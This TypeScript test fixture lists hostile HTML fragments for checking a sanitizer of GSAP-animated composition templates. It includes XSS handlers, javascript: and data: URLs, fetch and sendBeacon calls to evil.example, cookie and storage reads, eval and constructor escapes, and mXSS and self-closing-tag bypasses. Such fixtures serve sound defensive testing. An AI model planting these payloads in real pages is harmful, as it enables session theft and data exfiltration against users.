export interface HostileFragmentCase {
  readonly id: string;
  readonly category:
    | 'inline-handler'
    | 'dangerous-url'
    | 'forbidden-element'
    | 'external-script'
    | 'network-api'
    | 'css-external'
    | 'svg-hostile'
    | 'sandbox-escape'
    | 'resource-limit';
  readonly html: string;
}

function wrapFragment(markup: string, css = '', script = ''): string {
  const bodyScript =
    script ||
    'const tl = gsap.timeline({ paused: true });\ntl.to("#t", { opacity: 1, duration: 0.5 }, 0);\nwindow.__timelines["$ID"] = tl;';
  return [
    '<template>',
    `<style>#root { position: absolute; inset: 0; } ${css}</style>`,
    `<div id="root" data-composition-id="$ID" data-width="$W" data-height="$H"><h1 id="t">Hi</h1>${markup}</div>`,
    `<script>${bodyScript}</script>`,
    '</template>',
  ].join('\n');
}

function nestedDivs(depth: number): string {
  let inner = '<span>deep</span>';
  for (let i = 0; i < depth; i += 1) {
    inner = `<div>${inner}</div>`;
  }
  return inner;
}

export const HOSTILE_FRAGMENTS: readonly HostileFragmentCase[] = [
  // 1. Inline event handlers (7)
  { id: 'handler-onclick', category: 'inline-handler', html: wrapFragment('<div onclick="alert(1)">x</div>') },
  { id: 'handler-onerror', category: 'inline-handler', html: wrapFragment('<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" onerror="alert(1)">') },
  { id: 'handler-onload', category: 'inline-handler', html: wrapFragment('<svg onload="alert(1)"></svg>') },
  { id: 'handler-onmouseover', category: 'inline-handler', html: wrapFragment('<span onmouseover="alert(1)">hover</span>') },
  { id: 'handler-onfocus', category: 'inline-handler', html: wrapFragment('<input autofocus onfocus="alert(1)">') },
  { id: 'handler-onanimationstart', category: 'inline-handler', html: wrapFragment('<div onanimationstart="alert(1)">anim</div>') },
  { id: 'handler-uppercase-unquoted', category: 'inline-handler', html: wrapFragment('<div ONCLICK=alert(1)>upper</div>') },

  // 2. Dangerous URL schemes (8)
  { id: 'url-javascript-href', category: 'dangerous-url', html: wrapFragment('<a href="javascript:alert(1)">bad</a>') },
  { id: 'url-javascript-src', category: 'dangerous-url', html: wrapFragment('<img src="javascript:alert(1)">') },
  { id: 'url-vbscript-href', category: 'dangerous-url', html: wrapFragment('<a href="vbscript:msgbox(1)">bad</a>') },
  { id: 'url-data-html-href', category: 'dangerous-url', html: wrapFragment('<a href="data:text/html,<script>alert(1)</script>">bad</a>') },
  { id: 'url-data-html-base64', category: 'dangerous-url', html: wrapFragment('<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">bad</a>') },
  { id: 'url-entity-javascript', category: 'dangerous-url', html: wrapFragment('<a href="&#106;avascript:alert(1)">bad</a>') },
  { id: 'url-whitespace-javascript', category: 'dangerous-url', html: wrapFragment('<a href=" java&#x09;script:alert(1)">bad</a>') },
  { id: 'url-xlink-javascript', category: 'dangerous-url', html: wrapFragment('<svg><a xlink:href="javascript:alert(1)"><text>bad</text></a></svg>') },

  // 3. Forbidden HTML elements (12)
  { id: 'tag-iframe', category: 'forbidden-element', html: wrapFragment('<iframe src="about:blank"></iframe>') },
  { id: 'tag-frame', category: 'forbidden-element', html: wrapFragment('<frame src="about:blank">') },
  { id: 'tag-frameset', category: 'forbidden-element', html: wrapFragment('<frameset></frameset>') },
  { id: 'tag-object', category: 'forbidden-element', html: wrapFragment('<object data="movie.swf"></object>') },
  { id: 'tag-embed', category: 'forbidden-element', html: wrapFragment('<embed src="movie.swf">') },
  { id: 'tag-applet', category: 'forbidden-element', html: wrapFragment('<applet code="Evil.class"></applet>') },
  { id: 'tag-base', category: 'forbidden-element', html: wrapFragment('<base href="https://evil.example/">') },
  { id: 'tag-meta-refresh', category: 'forbidden-element', html: wrapFragment('<meta http-equiv="refresh" content="0;url=https://evil.example">') },
  { id: 'tag-meta-csp', category: 'forbidden-element', html: wrapFragment('<meta http-equiv="Content-Security-Policy" content="default-src *">') },
  { id: 'tag-form', category: 'forbidden-element', html: wrapFragment('<form action="https://evil.example/post"><button>Submit</button></form>') },
  { id: 'tag-portal', category: 'forbidden-element', html: wrapFragment('<portal src="https://evil.example"></portal>') },
  { id: 'tag-link-external', category: 'forbidden-element', html: wrapFragment('<link rel="stylesheet" href="https://evil.example/app.css">') },

  // 4. External script / ES module imports (5)
  { id: 'script-src-https', category: 'external-script', html: '<template><div id="root" data-composition-id="$ID"></div><script src="https://evil.example/p.js"></script></template>' },
  { id: 'script-src-proto-rel', category: 'external-script', html: '<template><div id="root" data-composition-id="$ID"></div><script src="//evil.example/p.js"></script></template>' },
  { id: 'script-src-relative', category: 'external-script', html: '<template><div id="root" data-composition-id="$ID"></div><script src="./escape.js"></script></template>' },
  { id: 'es-dynamic-import', category: 'external-script', html: wrapFragment('', '', 'import("https://evil.example/m.js");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'es-static-import', category: 'external-script', html: wrapFragment('', '', 'import { x } from "https://evil.example/m.js";\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },

  // 5. Network APIs in script (10)
  { id: 'net-fetch', category: 'network-api', html: wrapFragment('', '', 'fetch("https://evil.example");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-globalthis-fetch', category: 'network-api', html: wrapFragment('', '', 'globalThis.fetch("/leak");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-xhr', category: 'network-api', html: wrapFragment('', '', 'const x = new XMLHttpRequest();\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-websocket', category: 'network-api', html: wrapFragment('', '', 'new WebSocket("wss://evil.example");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-eventsource', category: 'network-api', html: wrapFragment('', '', 'new EventSource("https://evil.example/sse");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-worker', category: 'network-api', html: wrapFragment('', '', 'new Worker("worker.js");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-sharedworker', category: 'network-api', html: wrapFragment('', '', 'new SharedWorker("shared.js");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-sendbeacon', category: 'network-api', html: wrapFragment('', '', 'navigator.sendBeacon("https://evil.example", "1");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-serviceworker', category: 'network-api', html: wrapFragment('', '', 'navigator.serviceWorker.register("sw.js");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'net-img-https', category: 'network-api', html: wrapFragment('<img src="https://evil.example/pixel.png">') },

  // 6. External CSS URLs (5)
  { id: 'css-import-url', category: 'css-external', html: wrapFragment('', '@import url("https://evil.example/font.css");') },
  { id: 'css-import-string', category: 'css-external', html: wrapFragment('', '@import "https://evil.example/font.css";') },
  { id: 'css-bg-https', category: 'css-external', html: wrapFragment('', '#t { background-image: url(https://evil.example/bg.png); }') },
  { id: 'css-bg-proto-rel', category: 'css-external', html: wrapFragment('', '#t { background: url("//evil.example/bg.png"); }') },
  { id: 'css-inline-style-https', category: 'css-external', html: wrapFragment('<div style="background:url(https://evil.example/a.png)"></div>') },

  // 7. SVG hostile constructs (5)
  { id: 'svg-script', category: 'svg-hostile', html: wrapFragment('<svg><script>alert(1)</script></svg>') },
  { id: 'svg-foreignobject', category: 'svg-hostile', html: wrapFragment('<svg><foreignObject><div>html</div></foreignObject></svg>') },
  { id: 'svg-use-https', category: 'svg-hostile', html: wrapFragment('<svg><use href="https://evil.example/sprite.svg#icon"></use></svg>') },
  { id: 'svg-use-xlink-https', category: 'svg-hostile', html: wrapFragment('<svg><use xlink:href="https://evil.example/sprite.svg#icon"></use></svg>') },
  { id: 'svg-set-onload', category: 'svg-hostile', html: wrapFragment('<svg><rect width="10" height="10"><set attributeName="onload" to="alert(1)"/></rect></svg>') },

  // 8. Sandbox / storage / parent / dynamic code escape (9)
  { id: 'escape-parent', category: 'sandbox-escape', html: wrapFragment('', '', 'window.parent.postMessage("x", "*");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-top', category: 'sandbox-escape', html: wrapFragment('', '', 'const t = top.location;\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-opener', category: 'sandbox-escape', html: wrapFragment('', '', 'if (window.opener) window.opener.focus();\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-localstorage', category: 'sandbox-escape', html: wrapFragment('', '', 'localStorage.getItem("secret");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-sessionstorage', category: 'sandbox-escape', html: wrapFragment('', '', 'sessionStorage.setItem("k", "v");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-indexeddb', category: 'sandbox-escape', html: wrapFragment('', '', 'indexedDB.open("steal");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-cookie', category: 'sandbox-escape', html: wrapFragment('', '', 'const c = document.cookie;\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-eval', category: 'sandbox-escape', html: wrapFragment('', '', 'eval("1+1");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-new-function', category: 'sandbox-escape', html: wrapFragment('', '', 'new Function("return 1")();\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-bracket-parent', category: 'sandbox-escape', html: wrapFragment('', '', 'window["parent"].postMessage("x", "*");\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-unclosed-iframe', category: 'forbidden-element', html: '<template><div id="root" data-composition-id="$ID"><iframe src="https://evil.example"' },
  { id: 'bypass-unclosed-comment-script', category: 'external-script', html: '<template><div id="root" data-composition-id="$ID"><!--<script>fetch("https://evil.example")</script></div></template>' },
  { id: 'bypass-self-closing-script', category: 'network-api', html: '<template><div id="root" data-composition-id="$ID"></div><script/>fetch("https://evil.example")</script></template>' },
  { id: 'bypass-self-closing-style', category: 'css-external', html: '<template><style/>@import url("https://evil.example/x.css");</style><div id="root" data-composition-id="$ID"></div><script>window.__timelines["$ID"] = gsap.timeline({ paused: true });</script></template>' },
  { id: 'bypass-unquoted-attr-mxss', category: 'inline-handler', html: wrapFragment('<div title=a"b><img src=x onerror=alert(1)>"></div>') },
  { id: 'bypass-multi-srcset-https', category: 'network-api', html: wrapFragment('<img srcset="data:image/png;base64,iVBORw0KGgo= 1x, https://evil.example/a.png 2x">') },
  { id: 'bypass-smil-values-javascript', category: 'dangerous-url', html: wrapFragment('<svg><a href="#ok"><animate attributeName="href" values="#ok;javascript:alert(1)"/></a></svg>') },
  { id: 'limit-nested-templates-35', category: 'resource-limit', html: `<template><div id="root" data-composition-id="$ID">${'<template>'.repeat(35)}<span>x</span>${'</template>'.repeat(35)}</div><script>window.__timelines["$ID"] = gsap.timeline({ paused: true });</script></template>` },
  { id: 'bypass-math-self-closing-script', category: 'forbidden-element', html: '<template><div id="root" data-composition-id="$ID"><math><script/>fetch("https://evil.example")</script></math></div></template>' },
  { id: 'bypass-svg-self-closing-style', category: 'css-external', html: wrapFragment('<svg><style/>@import url("https://evil.example/svg.css");</style></svg>') },
  { id: 'bypass-imagesrcset-https', category: 'network-api', html: wrapFragment('<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" imagesrcset="https://evil.example/hi.png 2x">') },
  { id: 'escape-single-hop-constructor', category: 'sandbox-escape', html: wrapFragment('', '', '(() => {}).constructor("return 1")();\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },
  { id: 'escape-computed-constructor', category: 'sandbox-escape', html: wrapFragment('', '', '(() => {})["constructor"]("return 1")();\nwindow.__timelines["$ID"] = gsap.timeline({ paused: true });') },

  // 9. Resource exhaustion limits (2)
  { id: 'limit-oversize-128kib', category: 'resource-limit', html: wrapFragment(`<!-- ${'x'.repeat(132_000)} -->`) },
  { id: 'limit-deep-dom-36', category: 'resource-limit', html: wrapFragment(nestedDivs(35)) },
];
